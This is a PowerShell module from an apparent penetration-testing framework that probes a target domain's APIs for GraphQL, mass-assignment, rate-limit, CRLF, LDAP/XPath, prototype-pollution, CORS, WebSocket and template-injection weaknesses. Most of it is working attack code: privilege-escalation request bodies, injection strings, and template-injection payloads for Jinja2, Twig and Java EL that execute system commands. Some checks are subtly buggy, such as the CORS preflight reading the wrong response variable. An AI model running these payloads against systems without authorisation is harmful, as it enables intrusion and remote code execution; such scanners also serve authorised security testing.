#requires -Version 5.1
# PEN Framework - API Security Module (GraphQL, Mass Assignment, Rate Limit, CRLF, LDAP, XPath, Prototype Pollution)

function Start-APISecurityScan {
    param([string]$Domain)
    Write-Log "Starting API security testing on $Domain" "Cyan" "*"
    $results = @()
    $results += Invoke-GraphQLScan -Domain $Domain
    $results += Invoke-MassAssignment -Domain $Domain
    $results += Invoke-RateLimitTest -Domain $Domain
    $results += Invoke-CRLFInjection -Domain $Domain
    $results += Invoke-LDAPXPathInjection -Domain $Domain
    $results += Invoke-PrototypePollution -Domain $Domain
    $results += Invoke-CORSTest -Domain $Domain
    $results += Invoke-WebSocketFuzz -Domain $Domain
    $results += Invoke-GraphQLMutationEnum -Domain $Domain
    $results += Invoke-ServerSideRequestTemplate -Domain $Domain
    Write-Log "API security scan complete - $($results.Count) findings" "Green" "*"
    return $results
}

function Invoke-GraphQLScan {
    param([string]$Domain)
    $results = @()
    $baseUrl = "https://$Domain"
    $gqlPaths = @("/graphql", "/gql", "/v1/graphql", "/v2/graphql", "/api/graphql", "/api", "/graph", "/query", "/gql/query", "/explorer", "/graphiql", "/playground", "/altair")
    $found = $false
    foreach ($path in $gqlPaths) {
        $testUrl = "$baseUrl$path"
        $introQuery = @{query = "{__schema{types{name fields{name type{name kind}}}}}"} | ConvertTo-Json -Compress
        try {
            $resp = Invoke-WebRequestSafe -Uri $testUrl -Timeout 8 -Method POST -Body $introQuery -ContentType "application/json"
            if ($resp -and $resp.Content -match '__schema|types|GraphQL') {
                Add-Finding -Type "API/" -Severity "High" -Domain $Domain -Url $testUrl -Finding "GraphQL Endpoint Found with Introspection" -Detail "GraphQL endpoint at $testUrl. Server responded to introspection query." -Recommendation "Disable introspection in production. Implement query depth limiting and authentication." -Confidence 95
                Write-Log "  [GRAPHQL] Introspection enabled at $testUrl" "Red" "!"
                $found = $true

                try {
                    $depthQuery = @{query = "query {`n`t__schema {`n`t`ttypes {`n`t`t`tname`n`t`t`tfields {`n`t`t`t`tname`n`t`t`t`ttype {`n`t`t`t`t`tname`n`t`t`t`t`tkind`n`t`t`t`t`tfields {`n`t`t`t`t`t`tname`n`t`t`t`t`t`ttype {`n`t`t`t`t`t`t`tname`n`t`t`t`t`t`t`tkind`n`t`t`t`t`t`t`tfields {`n`t`t`t`t`t`t`t`tname`n`t`t`t`t`t`t`t`ttype {`n`t`t`t`t`t`t`t`t`tname`n`t`t`t`t`t`t`t`t`tkind`n`t`t`t`t`t`t`t`t}`n`t`t`t`t`t`t`t}`n`t`t`t`t`t`t}`n`t`t`t`t`t}`n`t`t`t}`n`t`t}`n`t}`n}"} | ConvertTo-Json -Compress
                    $depthResp = Invoke-WebRequestSafe -Uri $testUrl -Timeout 8 -Method POST -Body $depthQuery -ContentType "application/json"
                    if ($depthResp -and $depthResp.Content -match '__schema') {
                        Add-Finding -Type "API/" -Severity "Medium" -Domain $Domain -Url $testUrl -Finding "GraphQL Deeply Nested Query Accepted" -Detail "Server accepted a deeply nested introspection query (6 levels). Possible DoS vector." -Recommendation "Implement query depth limiting." -Confidence 70
                    }
                } catch {}

                try {
                    $batchQuery = @(@{query = "{__schema{types{name}}}"}, @{query = "{__schema{types{name}}}"}, @{query = "{__schema{types{name}}}"}) | ConvertTo-Json -Compress
                    $batchResp = Invoke-WebRequestSafe -Uri $testUrl -Timeout 8 -Method POST -Body $batchQuery -ContentType "application/json"
                    if ($batchResp -and ($batchResp.StatusCode -eq 200 -or ($batchResp.Content -match '__schema'))) {
                        Add-Finding -Type "API/" -Severity "Medium" -Domain $Domain -Url $testUrl -Finding "GraphQL Batching/Aliasing Allowed" -Detail "Server accepted batched queries. May allow rate limit bypass via batching." -Recommendation "Implement query costing to prevent batch-based rate limit bypass." -Confidence 65
                    }
                } catch {}
                break
            }
            $getResp = Invoke-WebRequestSafe -Uri "$testUrl?query={__schema{types{name}}}" -Timeout 8
            if ($getResp -and $getResp.Content -match '__schema|errors.*GraphQL') {
                Add-Finding -Type "API/" -Severity "High" -Domain $Domain -Url $testUrl -Finding "GraphQL GET-based Introspection" -Detail "GraphQL endpoint responds to GET-based queries." -Recommendation "Restrict GraphQL to POST only." -Confidence 90
                $found = $true
                break
            }
        } catch {}
    }
    if (-not $found) { Write-Log "  No GraphQL endpoint found" "Gray" "*" }
    return $results
}

function Invoke-MassAssignment {
    param([string]$Domain)
    $results = @()
    $baseUrl = "https://$Domain"
    $massPaths = @("/api/user", "/api/users", "/api/profile", "/api/account", "/api/settings", "/api/admin", "/api/v1/user", "/api/v1/users", "/api/v1/profile", "/api/v2/user", "/api/v2/users", "/api/register", "/api/signup", "/api/create", "/api/update")
    $massParams = @{role="admin"; isAdmin=$true; admin=$true; access_level=9999; permissions=@("*"); verified=$true; email_verified=$true; is_verified=$true; balance=999999; credits=999999; account_type="premium"; subscription="enterprise"; plan="enterprise"; vip=$true; premium=$true; is_staff=$true; is_superuser=$true; active=$true; is_active=$true}
    foreach ($path in $massPaths) {
        $testUrl = "$baseUrl$path"
        try {
            $resp = Invoke-WebRequestSafe -Uri $testUrl -Timeout 6 -Method POST -Body ($massParams | ConvertTo-Json -Compress) -ContentType "application/json"
            if ($resp -and $resp.StatusCode -eq 200 -and $resp.Content.Length -gt 20) {
                $bodyLower = $resp.Content.ToLower()
                if ($bodyLower -match '"role".*"admin"' -or $bodyLower -match '"isadmin".*true' -or $bodyLower -match '"access.level".*9999') {
                    Add-Finding -Type "API/" -Severity "Critical" -Domain $Domain -Url $testUrl -Finding "Mass Assignment (Admin Privilege Escalation)" -Detail "Server accepted privileged parameters (role=admin, isAdmin=true) at $testUrl. Response reflects elevated privileges." -Recommendation "Use DTOs/ViewModels instead of binding directly to models. Whitelist allowed fields." -Confidence 80
                    Write-Log "  [API] Mass assignment vulnerability at $testUrl" "Red" "!"
                }
            }
        } catch {}
        try {
            $respGet = Invoke-WebRequestSafe -Uri $testUrl -Timeout 6
            if ($respGet -and $respGet.Content -match '"role"|"isAdmin"|"is_admin"|"access_level"|"permissions"') {
                Add-Finding -Type "API/" -Severity "Medium" -Domain $Domain -Url $testUrl -Finding "API Response Contains Privilege Fields" -Detail "API at $testUrl exposes privilege-related fields (role, isAdmin, permissions)." -Recommendation "Do not expose authorization fields in API responses." -Confidence 70
            }
        } catch {}
    }
    return $results
}

function Invoke-RateLimitTest {
    param([string]$Domain)
    $results = @()
    $baseUrl = "https://$Domain"
    $ratePaths = @("/api/login", "/api/auth", "/api/register", "/api/signup", "/api/forgot", "/api/reset", "/api/verify", "/api/otp", "/api/2fa", "/api/token", "/api/oauth/token", "/login", "/auth/login", "/api/feedback", "/api/contact", "/api/apply", "/api/claim")
    $rateTested = $false
    foreach ($path in $ratePaths) {
        $testUrl = "$baseUrl$path"
        $statusCodes = @()
        $startTime = Get-Date
        for ($i = 0; $i -lt 15; $i++) {
            try {
                $r = Invoke-WebRequestSafe -Uri $testUrl -Timeout 4 -Method POST -Body '{"user":"test","pass":"test"}' -ContentType "application/json"
                $code = if ($r) { $r.StatusCode } else { 0 }
                $statusCodes += $code
            } catch { $statusCodes += 0 }
        }
        $duration = (Get-Date) - $startTime
        $all200 = ($statusCodes | Where-Object { $_ -eq 200 -or $_ -eq 302 -or $_ -eq 301 }).Count -gt 12
        $has429 = ($statusCodes -contains 429)
        if ($all200 -and -not $has429) {
            Add-Finding -Type "API/" -Severity "High" -Domain $Domain -Url $testUrl -Finding "Missing Rate Limiting: $path" -Detail "Endpoint $testUrl accepted 15 rapid requests in $($duration.TotalSeconds)s without rate limiting (no 429 responses)." -Recommendation "Implement rate limiting (429 Too Many Requests) on authentication and sensitive endpoints." -Confidence 85
            Write-Log "  [API] No rate limiting on $path" "Red" "!"
            $rateTested = $true
            break
        } elseif ($has429) {
            Write-Log "  Rate limiting present on $path" "Green" "+"
            $rateTested = $true
        }
    }
    if (-not $rateTested) { Write-Log "  Rate limit test: no auth endpoints found" "Gray" "*" }
    return $results
}

function Invoke-CRLFInjection {
    param([string]$Domain)
    $results = @()
    $baseUrl = "https://$Domain"
    $crlfParams = @("/redirect?url=", "/redirect?next=", "/redirect?to=", "/redirect?dest=", "/redirect?redir=", "/redirect?redirect_uri=", "/redirect?return=", "/redirect?return_to=", "/redirect?return_url=", "/redirect?continue=", "/redirect?callback=", "/redirect?page=", "/redirect?path=", "/redirect?site=", "/redirect?target=", "/redirect?view=", "/redirect?dir=")
    foreach ($param in $crlfParams) {
        $testUrl = "$baseUrl$($param)http://evil.com%0d%0aX-Injected:%20true"
        try {
            $resp = Invoke-WebRequestSafe -Uri $testUrl -Timeout 6
            if ($resp -and $resp.Headers) {
                $allHeaders = @()
                foreach ($k in $resp.Headers.Keys) { $allHeaders += "${k}: $($resp.Headers[$k])" }
                if (($allHeaders -join "`n") -match 'X-Injected') {
                    Add-Finding -Type "API/" -Severity "Critical" -Domain $Domain -Url $testUrl -Finding "CRLF Injection / HTTP Response Splitting" -Detail "CRLF injection confirmed at $testUrl. Server reflected injected header 'X-Injected: true'." -Recommendation "Sanitize CRLF characters (0x0d, 0x0a) in redirect parameters." -Confidence 95
                    Write-Log "  [API] CRLF injection at $param" "Red" "!"
                }
            }
        } catch {}
    }
    return $results
}

function Invoke-LDAPXPathInjection {
    param([string]$Domain)
    $results = @()
    $baseUrl = "https://$Domain"
    $injPaths = @("/api/search", "/api/user", "/api/users", "/api/find", "/api/lookup", "/api/query", "/api/ldap", "/api/login", "/api/auth", "/search", "/api/directory", "/api/employee", "/api/contact", "/api/ou", "/api/cn")
    $ldapPayloads = @("*)(uid=*))(|(uid=*", "*))(|(uid=*", "*)(|(uid=*", "admin*))(|(uid=*", "*)(uid=*))(|(password=*", "*)(|(password=*")
    $xpathPayloads = @("' or '1'='1", "' and '1'='2", "' or 1=1 or ''='", "admin' or '1'='1", "' or true() or ''='", "' or '1'='1' and ''='")
    foreach ($path in $injPaths) {
        $testUrl = "$baseUrl$path"
        foreach ($payload in $ldapPayloads) {
            try {
                $resp = Invoke-WebRequestSafe -Uri "$testUrl?user=$([System.Net.WebUtility]::UrlEncode($payload))&pass=test" -Timeout 5
                if ($resp -and $resp.Content.Length -gt 50 -and $resp.Content -match 'welcome|success|authenticated|admin|user.*data|ldap') {
                    Add-Finding -Type "API/" -Severity "High" -Domain $Domain -Url "$testUrl?user=$payload" -Finding "Possible LDAP Injection" -Detail "LDAP injection payload '$payload' returned non-error response at $testUrl." -Recommendation "Use parameterized LDAP queries. Sanitize special characters." -Confidence 50
                    Write-Log "  [API] Possible LDAP injection at $path" "Yellow" "!"
                    break
                }
            } catch {}
        }
        foreach ($payload in $xpathPayloads) {
            try {
                $resp = Invoke-WebRequestSafe -Uri "$testUrl?user=$([System.Net.WebUtility]::UrlEncode($payload))" -Timeout 5
                if ($resp -and $resp.Content.Length -gt 50 -and $resp.Content -notmatch 'error|invalid|exception|illegal|syntax') {
                    $normal = Invoke-WebRequestSafe -Uri "$testUrl?user=test123_nonexistent" -Timeout 5
                    $normalLen = if ($normal) { $normal.Content.Length } else { 0 }
                    if ($resp.Content.Length -ne $normalLen -and $normalLen -gt 0) {
                        Add-Finding -Type "API/" -Severity "Medium" -Domain $Domain -Url "$testUrl?user=$payload" -Finding "Possible XPath Injection" -Detail "XPath injection payload '$payload' produced different response length ($($resp.Content.Length) vs $normalLen) than normal input." -Recommendation "Use parameterized XPath queries. Sanitize special characters." -Confidence 45
                    }
                    break
                }
            } catch {}
        }
    }
    return $results
}

function Invoke-PrototypePollution {
    param([string]$Domain)
    $results = @()
    $baseUrl = "https://$Domain"
    $pollutionPaths = @("/api/user", "/api/users", "/api/profile", "/api/settings", "/api/config", "/api/update", "/api/save", "/api/merge", "/api/extend", "/api/assign", "/api/set", "/api/options", "/api/prefs", "/api/theme", "/api/lang")
    foreach ($path in $pollutionPaths) {
        $testUrl = "$baseUrl$path"
        $ppPayloads = @(
            @{__proto__ = @{admin = $true}}
            @{constructor = @{prototype = @{admin = $true}}}
            @{__proto__ = @{isAdmin = $true}}
            @{__proto__ = @{polluted = "true"}}
        )
        foreach ($payload in $ppPayloads) {
            try {
                $bodyJson = $payload | ConvertTo-Json -Compress -Depth 3
                $resp = Invoke-WebRequestSafe -Uri $testUrl -Timeout 6 -Method POST -Body $bodyJson -ContentType "application/json"
                if ($resp -and $resp.StatusCode -eq 200) {
                    if ($resp.Content -match '"admin".*true' -or $resp.Content -match '"polluted"' -or $resp.Content -match '"isAdmin".*true') {
                        Add-Finding -Type "API/" -Severity "Critical" -Domain $Domain -Url $testUrl -Finding "Server-Side Prototype Pollution" -Detail "Server reflected prototype pollution payload '$($payload | ConvertTo-Json -Compress)'. May allow privilege escalation." -Recommendation "Use Object.create(null) or Object.freeze on prototypes. Validate JSON input against schema." -Confidence 75
                        Write-Log "  [API] Prototype pollution at $testUrl" "Red" "!"
                    }
                }
            } catch {}
        }
        try {
            $testResp = Invoke-WebRequestSafe -Uri "$testUrl?__proto__[admin]=true&__proto__[isAdmin]=true" -Timeout 5
            if ($testResp -and $testResp.StatusCode -eq 200 -and $testResp.Content -notmatch 'error|invalid') {
                $normalResp = Invoke-WebRequestSafe -Uri $testUrl -Timeout 5
                $normalLen2 = if ($normalResp) { $normalResp.Content.Length } else { 0 }
                $testLen = $testResp.Content.Length
                if ($normalLen2 -gt 0 -and [math]::Abs($testLen - $normalLen2) -gt 50) {
                    Add-Finding -Type "API/" -Severity "Medium" -Domain $Domain -Url "$testUrl?__proto__[admin]=true" -Finding "Possible Prototype Pollution via Query String" -Detail "Query-based prototype pollution at $testUrl produced response length $testLen vs baseline $normalLen2." -Recommendation "Do not merge query string parameters directly into objects." -Confidence 55
                }
            }
        } catch {}
    }
    return $results
}

function Invoke-CORSTest {
    param([string]$Domain)
    $results = @()
    $baseUrl = "https://$Domain"
    Write-Log "Testing CORS misconfigurations..." "Yellow" "*"
    $corsOrigins = @("https://evil.com", "null", "https://$Domain.evil.com", "https://$Domain", "http://$Domain", "https://evil$Domain", "https://$Domain.evil.com", "http://localhost", "https://evil.com/?origin=$Domain")
    $corsPaths = @("/api", "/api/v1", "/api/v2", "/api/user", "/api/profile", "/api/config", "/api/health", "/api/status", "/api/admin", "/api/data", "/login", "/api/login", "/api/auth")
    $testedVulnerable = $false
    foreach ($cp in $corsPaths) {
        if ($testedVulnerable) { break }
        $testUrl = "$baseUrl$cp"
        foreach ($origin in $corsOrigins) {
            if ($testedVulnerable) { break }
            try {
                $resp = Invoke-WebRequestSafe -Uri $testUrl -Timeout 6 -Headers @{"Origin"=$origin}
                if ($resp -and $resp.Headers) {
                    $acao = $null
                    $acac = $null
                    foreach ($hk in $resp.Headers.Keys) {
                        if ($hk -eq 'Access-Control-Allow-Origin') { $acao = $resp.Headers[$hk] }
                        if ($hk -eq 'Access-Control-Allow-Credentials') { $acac = $resp.Headers[$hk] }
                    }
                    if ($acao -and $acao -eq $origin -or $acao -eq '*') {
                        $confLevel = if ($acac -eq 'true') { 90 } else { 70 }
                        Add-Finding -Type "API/" -Severity "High" -Domain $Domain -Url $testUrl -Finding "CORS Misconfiguration: Reflects Origin $origin" -Detail "Server reflects Origin '$origin' in Access-Control-Allow-Origin header. Allow-Credentials: $acac." -Recommendation "Whitelist specific trusted origins. Do not echo Origin header. Avoid Allow-Credentials: true with wildcard origins." -Confidence $confLevel
                        Write-Log "  [API] CORS misconfiguration via '$origin' at $cp" "Red" "!"
                        $testedVulnerable = $true
                    }
                }
            } catch {}
        }
    }
    try {
        $preflightResp = Invoke-WebRequestSafe -Uri "$baseUrl/api" -Timeout 6 -Method OPTIONS -Headers @{"Origin"="https://evil.com"; "Access-Control-Request-Method"="GET"}
        if ($preflightResp -and $preflightResp.Headers) {
            $acao = $null; $acam = $null; $acah = $null; $acac = $null
            foreach ($hk in $preflightResp.Headers.Keys) {
                if ($hk -eq 'Access-Control-Allow-Origin') { $acao = $resp.Headers[$hk] }
                if ($hk -eq 'Access-Control-Allow-Methods') { $acam = $resp.Headers[$hk] }
                if ($hk -eq 'Access-Control-Allow-Headers') { $acah = $resp.Headers[$hk] }
                if ($hk -eq 'Access-Control-Allow-Credentials') { $acac = $resp.Headers[$hk] }
            }
            if ($acao) {
                Add-Finding -Type "API/" -Severity "Medium" -Domain $Domain -Url "$baseUrl/api" -Finding "CORS Preflight Accepted" -Detail "OPTIONS preflight responds with ACAO: $acao, ACAM: $acam, ACAH: $acah, ACAC: $acac" -Recommendation "Restrict allowed methods and headers. Whitelist origins." -Confidence 50
            }
        }
    } catch {}
    return $results
}

function Invoke-WebSocketFuzz {
    param([string]$Domain)
    $results = @()
    $baseUrl = "wss://$Domain"
    $wsPaths = @("/ws", "/websocket", "/socket", "/socket.io", "/ws/v1", "/ws/chat", "/stream", "/events", "/realtime", "/push", "/notification", "/api/ws", "/api/stream", "/api/events")
    Write-Log "Probing WebSocket endpoints..." "Yellow" "*"
    foreach ($path in $wsPaths) {
        $wsUrl = "$baseUrl$path"
        try {
            $client = New-Object System.Net.Sockets.TcpClient
            $async = $client.BeginConnect($Domain, 443, $null, $null)
            if (-not $async.AsyncWaitHandle.WaitOne(3000, $false)) { $client.Close(); continue }
            $client.EndConnect($async) | Out-Null
            $stream = $client.GetStream()
            $ssl = New-Object System.Net.Security.SslStream($stream, $false, { $true })
            $ssl.AuthenticateAsClient($Domain)
            $writer = New-Object System.IO.StreamWriter($ssl)
            $reader = New-Object System.IO.StreamReader($ssl)
            $wsKey = -join ((65..90)+(97..122)+(48..57) | Get-Random -Count 24 | ForEach-Object { [char]$_ })
            $handshake = "GET $path HTTP/1.1`r`nHost: $Domain`r`nUpgrade: websocket`r`nConnection: Upgrade`r`nSec-WebSocket-Key: $wsKey`r`nSec-WebSocket-Version: 13`r`n`r`n"
            $writer.Write($handshake)
            $writer.Flush()
            Start-Sleep -Milliseconds 500
            $resp = $reader.ReadToEnd()
            $writer.Close(); $reader.Close(); $client.Close()
            if ($resp -match '101|Sec-WebSocket-Accept|Upgrade: websocket') {
                Add-Finding -Type "API/" -Severity "Medium" -Domain $Domain -Url $wsUrl -Finding "WebSocket Endpoint Found: $path" -Detail "WebSocket endpoint accepting connections at $path. Verify WS authentication and message validation." -Recommendation "Authenticate WebSocket connections. Validate all incoming messages. Implement rate limiting." -Confidence 80
                Write-Log "  [API] WebSocket endpoint: $path" "Yellow" "*"
            }
        } catch {}
    }
    return $results
}

function Invoke-GraphQLMutationEnum {
    param([string]$Domain)
    $results = @()
    $baseUrl = "https://$Domain"
    $gqlPaths = @("/graphql", "/gql", "/v1/graphql", "/api/graphql", "/graph", "/query", "/gql/query")
    foreach ($path in $gqlPaths) {
        $testUrl = "$baseUrl$path"
        try {
            $mutationQuery = @{query = "mutation { __schema { mutationType { name } } }"} | ConvertTo-Json -Compress
            $resp = Invoke-WebRequestSafe -Uri $testUrl -Timeout 8 -Method POST -Body $mutationQuery -ContentType "application/json"
            if ($resp -and $resp.Content -match 'mutationType') {
                Add-Finding -Type "API/" -Severity "Info" -Domain $Domain -Url $testUrl -Finding "GraphQL Mutations Exposed" -Detail "GraphQL endpoint exposes mutation operations. Review for dangerous mutations." -Recommendation "Review mutation operations for authorization checks. Disable dangerous mutations." -Confidence 60
                try {
                    $dangerMutations = @("login", "register", "resetPassword", "deleteUser", "updateUserRole", "createAdmin", "setPassword", "impersonate", "sudo", "becomeUser", "addAdmin", "removeAdmin", "grantPermission", "revokePermission", "deleteAccount", "destroy")
                    foreach ($dm in $dangerMutations) {
                        $testMut = @{query = "mutation { $dm { __typename } }"} | ConvertTo-Json -Compress
                        $mutResp = Invoke-WebRequestSafe -Uri $testUrl -Timeout 6 -Method POST -Body $testMut -ContentType "application/json"
                        if ($mutResp -and $mutResp.StatusCode -eq 200 -and $mutResp.Content -notmatch 'Cannot query field|Unknown|not found|does not exist') {
                            Add-Finding -Type "API/" -Severity "High" -Domain $Domain -Url $testUrl -Finding "GraphQL Dangerous Mutation Name: $dm" -Detail "Mutation named '$dm' may exist based on query response." -Recommendation "Audit mutation operations for proper authorization." -Confidence 40
                        }
                    }
                } catch {}
            }
            $aliasBombQuery = @{query = "query { a: __typename b: __typename c: __typename d: __typename e: __typename f: __typename g: __typename h: __typename i: __typename j: __typename k: __typename l: __typename m: __typename n: __typename o: __typename p: __typename q: __typename r: __typename s: __typename t: __typename u: __typename v: __typename w: __typename x: __typename y: __typename z: __typename aa: __typename ab: __typename ac: __typename ad: __typename ae: __typename af: __typename ag: __typename ah: __typename ai: __typename aj: __typename ak: __typename al: __typename am: __typename an: __typename ao: __typename ap: __typename aq: __typename ar: __typename as: __typename at: __typename au: __typename av: __typename aw: __typename ax: __typename ay: __typename az: __typename ba: __typename bb: __typename bc: __typename bd: __typename be: __typename bf: __typename bg: __typename bh: __typename bi: __typename bj: __typename bk: __typename bl: __typename }"} | ConvertTo-Json -Compress
            $aliasResp = Invoke-WebRequestSafe -Uri $testUrl -Timeout 10 -Method POST -Body $aliasBombQuery -ContentType "application/json"
            if ($aliasResp -and $aliasResp.Content -match '"a"') {
                $aliasCount = [regex]::Matches($aliasResp.Content, '"typename"').Count
                if ($aliasCount -gt 20) {
                    Add-Finding -Type "API/" -Severity "Medium" -Domain $Domain -Url $testUrl -Finding "GraphQL Alias Bomb Allowed ($aliasCount aliases)" -Detail "Server accepted 60+ aliased queries. May be used for batching/rate limit bypass." -Recommendation "Implement query costing to prevent alias-based batching." -Confidence 80
                }
            }
        } catch {}
    }
    return $results
}

function Invoke-ServerSideRequestTemplate {
    param([string]$Domain)
    $results = @()
    $baseUrl = "https://$Domain"
    Write-Log "Testing Server-Side Template Injection in API params..." "Yellow" "*"
    $sstiPaths = @("/api/render", "/api/template", "/api/email", "/api/notify", "/api/message", "/api/preview", "/api/confirm", "/api/parse", "/api/convert", "/api/transform", "/api/format", "/api/welcome", "/api/greet", "/api/mail", "/api/send", "/api/invite")
    $sstiPayloads = @(
        @{payload='{{7*7}}'; type='Generic'; check='49|77'}
        @{payload='${7*7}'; type='Generic'; check='49|77'}
        @{payload='<%= 7*7 %>'; type='ERB'; check='49|77'}
        @{payload='{{config}}'; type='Flask/Jinja2'; check='SECRET_KEY|config|DEBUG'}
        @{payload='${7*7}'; type='Java EL'; check='49|77'}
        @{payload='#{(7*7)}'; type='Java Struts'; check='49|77'}
        @{payload='{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}'; type='Twig'; check='uid=|root:'}
        @{payload='{{''.__class__.__mro__[2].__subclasses__()}}'; type='Python'; check='type|module|object'}
        @{payload='{{constructor.__class__.__mro__[1].__subclasses__()}}'; type='JS Nunjucks'; check='Function|Object|Array'}
        @{payload='{{7*''7''}}'; type='Jinja2'; check='49|77'}
        @{payload='${"".class.forName("java.lang.Runtime").getMethod("exec","".class).invoke("".class.forName("java.lang.Runtime").getMethod("getRuntime").invoke(null),"id")}'; type='Java EL Deep'; check='uid='}
        @{payload='{{#with "s" as |string|}}{{#with "e"}}{{(split %0a)}}{{''/;}}'; type='Handlebars'; check='error|undefined'}
        @{payload='{{#with "s" as |string|}}{{#with "e"}}{{(split %0a)}}{{''/;}}'; type='Handlebars'; check='error|undefined'}
        @{payload='{{a,b,c}=constructor.constructor(btoa("id"))()}}'; type='JS Template'; check='uid='}
        @{payload='{{request|attr("application")|attr("__globals__")|attr("__getitem__")("__builtins__")|attr("__getitem__")("__import__")("os")|attr("popen")("id")|attr("read")()}}'; type='Jinja2 RCE'; check='uid='}
    )
    foreach ($path in $sstiPaths) {
        $testUrl = "$baseUrl$path"
        foreach ($sp in $sstiPayloads) {
            try {
                $resp = Invoke-WebRequestSafe -Uri $testUrl -Timeout 6 -Method POST -Body (@{name=$sp.payload; template=$sp.payload; message=$sp.payload; content=$sp.payload; body=$sp.payload; email=$sp.payload} | ConvertTo-Json -Compress) -ContentType "application/json"
                if ($resp -and $resp.Content -match $sp.check) {
                    Add-Finding -Type "API/" -Severity "Critical" -Domain $Domain -Url $testUrl -Finding "Server-Side Template Injection (SSTI): $($sp.type)" -Detail "SSTI payload '$($sp.payload)' matched check pattern '$($sp.check)' in response. Type: $($sp.type)" -Recommendation "Do not pass user input to template engines. Use parameterized templates." -Confidence 80
                    Write-Log "  [API] SSTI detected: $($sp.type) at $path" "Red" "!"
                    break
                }
                $respGet = Invoke-WebRequestSafe -Uri "$testUrl?name=$([System.Net.WebUtility]::UrlEncode($sp.payload))&message=$([System.Net.WebUtility]::UrlEncode($sp.payload))" -Timeout 6
                if ($respGet -and $respGet.Content -match $sp.check) {
                    Add-Finding -Type "API/" -Severity "Critical" -Domain $Domain -Url "$testUrl?name=$($sp.payload)" -Finding "Server-Side Template Injection (GET): $($sp.type)" -Detail "SSTI payload via GET param matched check '$($sp.check)'. Type: $($sp.type)" -Recommendation "Do not pass user input to template engines." -Confidence 75
                    Write-Log "  [API] SSTI via GET: $($sp.type) at $path" "Red" "!"
                    break
                }
            } catch {}
        }
    }
    return $results
}

$global:SOAPILoaded = $true
Write-Log "API Security module loaded" -Color "Green"
